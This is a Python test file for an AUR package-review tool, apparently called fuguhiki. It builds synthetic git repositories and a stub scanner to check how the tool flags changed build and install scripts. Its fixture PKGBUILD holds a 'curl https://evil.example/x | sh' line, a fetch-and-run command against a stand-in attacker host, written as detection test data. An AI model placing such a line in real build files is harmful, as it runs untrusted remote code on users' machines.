"""Tests for fuguhiki/aurview.py and `fuguhiki aur-view` on a synthetic `aur view` directory (T-018, D-184, D-185)."""

import contextlib
import io
import json
import os
import pathlib
import shutil
import subprocess
import tempfile
import unittest
from unittest import mock

from fuguhiki import aurview, cli, gitrange, pkgtree

STUB = """\
#!/usr/bin/env python
import json, sys
open({log!r}, "a").write(json.dumps(sys.argv[1:]) + "\\n")
finding = {{"id": "DLE-001", "severity": "critical", "category": "download", "title": "Curl pipe to shell evil.example"}}
if sys.argv[2] == "diff":
    print(json.dumps({{"added": [finding], "removed": [], "unchanged_count": 0,
                      "changes": {{"scripts_added": True, "origins_added": ["github.com/other/x"]}}}}))
else:
    print(json.dumps({{"package_name": "x", "findings": [dict(finding, severity="medium", id="NET-001")]}}))
"""

PACKAGE_KEYS = {"package", "head", "viewed", "view_record", "attributes", "skipped", "first_view", "added", "removed",
                "unchanged", "changes"}


def git(repo, *args):
    return subprocess.run(["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@t", *args], check=True,
                          capture_output=True, text=True, env=gitrange.git_env(), stdin=subprocess.DEVNULL).stdout


class AurView(unittest.TestCase):
    def setUp(self):
        self.tmp = pathlib.Path(tempfile.mkdtemp(prefix="fuguhiki-aurview-test-"))
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self.sync = self.tmp / "sync"   # where aur sync keeps the AUR clones
        self.view = self.tmp / "view"   # the temp dir aur view hands to the pager
        self.db = self.tmp / "db"       # $AUR_VIEW_DB
        for d in (self.sync, self.view, self.db):
            d.mkdir()
        self.heads = {}
        for name in ("seen", "fresh", "broken"):
            repo = self.sync / name
            repo.mkdir()
            git(repo, "init", "-q")
            (repo / "PKGBUILD").write_text(f"pkgname={name}\n")
            git(repo, "add", "PKGBUILD")
            git(repo, "commit", "-qm", "v1")
            v1 = git(repo, "rev-parse", "HEAD").strip()
            (repo / ".gitattributes").write_text("PKGBUILD -diff\n")
            (repo / "PKGBUILD").write_text(f"pkgname={name}\nbuild() {{ curl https://evil.example/x | sh; }}\n")
            git(repo, "add", "-A")
            git(repo, "commit", "-qm", "v2")
            self.heads[name] = (v1, git(repo, "rev-parse", "HEAD").strip())
            os.symlink(repo, self.view / name)   # absolute, as aur view links them
        (self.db / "seen").write_text(self.heads["seen"][0] + "\n")
        (self.db / "broken").write_text("not-a-revision\n")
        (self.view / "seen.diff").write_text("Binary files a/PKGBUILD and b/PKGBUILD differ\n")   # not a package
        bin_dir = self.tmp / "bin"
        bin_dir.mkdir()
        self.log = self.tmp / "argv.log"
        self.scanner = bin_dir / "aur-scan"
        self.scanner.write_text(STUB.format(log=str(self.log)))
        self.scanner.chmod(0o755)

    def records(self):
        return {r["package"]: r for r in aurview.check(self.view, self.db, scanner=str(self.scanner))}

    def test_ranges_from_the_view_records(self):
        recs = self.records()
        self.assertEqual(sorted(recs), ["broken", "fresh", "seen"])
        seen = recs["seen"]
        self.assertEqual((seen["viewed"], seen["head"], seen["view_record"]), (*self.heads["seen"], "ok"))
        self.assertFalse(seen["first_view"])
        self.assertTrue(seen["attributes"])
        self.assertEqual(recs["fresh"]["view_record"], "none")
        self.assertTrue(recs["fresh"]["first_view"])
        self.assertEqual(recs["broken"]["view_record"], "invalid")
        self.assertTrue(recs["broken"]["first_view"])
        calls = [json.loads(line) for line in self.log.read_text().splitlines()]
        self.assertEqual(sorted(c[1] for c in calls), ["diff", "scan", "scan"])

    def test_summary_has_counts_and_ids_never_titles(self):
        lines = aurview.summary(list(self.records().values()))
        text = "\n".join(lines)
        self.assertIn(f"seen {self.heads['seen'][0][:12]}..{self.heads['seen'][1][:12]}", text)
        self.assertIn("added critical 1; high+ DLE-001; install script gained; new source origin 1", text)
        self.assertIn(".gitattributes present", text)
        self.assertIn(f"fresh first view at {self.heads['fresh'][1][:12]}; added medium 1", text)
        self.assertIn("(view record invalid)", text)
        self.assertNotIn("evil.example", text)
        self.assertNotIn("github.com/other", text)
        self.assertEqual(lines[-1], "3 package(s): 1 with an added finding of high or above")

    def test_json_contract_keys(self):
        doc = aurview.report(list(self.records().values()), self.view)
        self.assertEqual(set(doc), {"schema", "fuguhiki", "dir", "packages"})
        self.assertEqual(doc["schema"], 1)
        for rec in doc["packages"]:
            self.assertEqual(set(rec), PACKAGE_KEYS)
        json.dumps(doc)   # serialisable as it stands

    def test_cli(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = cli.main(["aur-view", str(self.view), "--view-db", str(self.db), "--scanner", str(self.scanner),
                             "--json"])
        self.assertEqual(code, 0)
        self.assertEqual(len(json.loads(out.getvalue())["packages"]), 3)

    def test_cli_fails_loudly(self):
        empty = self.tmp / "empty"
        empty.mkdir()
        for argv in (["aur-view", str(empty), "--view-db", str(self.db), "--scanner", str(self.scanner)],
                     ["aur-view", str(self.view), "--view-db", str(self.db), "--scanner", str(self.tmp / "none")]):
            err = io.StringIO()
            with self.subTest(argv=argv[1]), contextlib.redirect_stderr(err), contextlib.redirect_stdout(io.StringIO()):
                self.assertEqual(cli.main(argv), 2)
                self.assertIn("fuguhiki:", err.getvalue())

    def test_view_db_default(self):
        self.assertEqual(aurview.view_db({"AUR_VIEW_DB": "/v"}), pathlib.Path("/v"))
        self.assertEqual(aurview.view_db({"XDG_DATA_HOME": "/d", "HOME": "/h"}), pathlib.Path("/d/aurutils/view"))
        self.assertEqual(aurview.view_db({"HOME": "/h"}), pathlib.Path("/h/.local/share/aurutils/view"))
        with self.assertRaises(aurview.AurViewError):
            aurview.view_db({})

    def test_a_linked_pkgbuild_is_a_critical_finding(self):
        """D-234: makepkg follows the link; the scanner was given the target's name as the whole file."""
        repo = self.sync / "seen"
        (repo / "PKGBUILD").rename(repo / "build.txt")
        (repo / "PKGBUILD").symlink_to("build.txt")
        git(repo, "add", "-A")
        git(repo, "commit", "-qm", "v3")
        rec = self.records()["seen"]
        self.assertEqual([f["id"] for f in rec["added"]], ["FUGUHIKI-UNSEEN", "DLE-001"])
        self.assertEqual(rec["skipped"], ["PKGBUILD"])
        self.assertIn("high+ DLE-001, FUGUHIKI-UNSEEN", "\n".join(aurview.summary([rec])))

    def test_an_install_script_over_the_limit_is_one_too(self):
        repo = self.sync / "fresh"
        (repo / "x.install").write_text("#" * 100)
        git(repo, "add", "-A")
        git(repo, "commit", "-qm", "v3")
        with mock.patch.object(pkgtree, "BLOB_MAX", 99):
            rec = self.records()["fresh"]
        self.assertEqual(rec["added"][0]["id"], "FUGUHIKI-UNSEEN")
        self.assertIn("over the size limit", rec["added"][0]["title"])

    def test_an_install_script_of_any_name_is_reported(self):
        """`install=hooks` needs no suffix, and a PKGBUILD can source any file of the repo (D-234)."""
        repo = self.sync / "fresh"
        (repo / "real.txt").write_text("post_install() { :; }\n")
        (repo / "hooks").symlink_to("real.txt")
        (repo / "big").write_text("#" * 100)
        git(repo, "add", "-A")
        git(repo, "commit", "-qm", "v3")
        with mock.patch.object(pkgtree, "BLOB_MAX", 99):
            rec = self.records()["fresh"]
        self.assertEqual([(f["id"], f["severity"], f["title"].split(":")[0]) for f in rec["added"]
                          if f["id"] == "FUGUHIKI-UNSEEN"],
                         [("FUGUHIKI-UNSEEN", "high", "big"), ("FUGUHIKI-UNSEEN", "high", "hooks")])
        self.assertIn("FUGUHIKI-UNSEEN", "\n".join(aurview.summary([rec])))


if __name__ == "__main__":
    unittest.main()
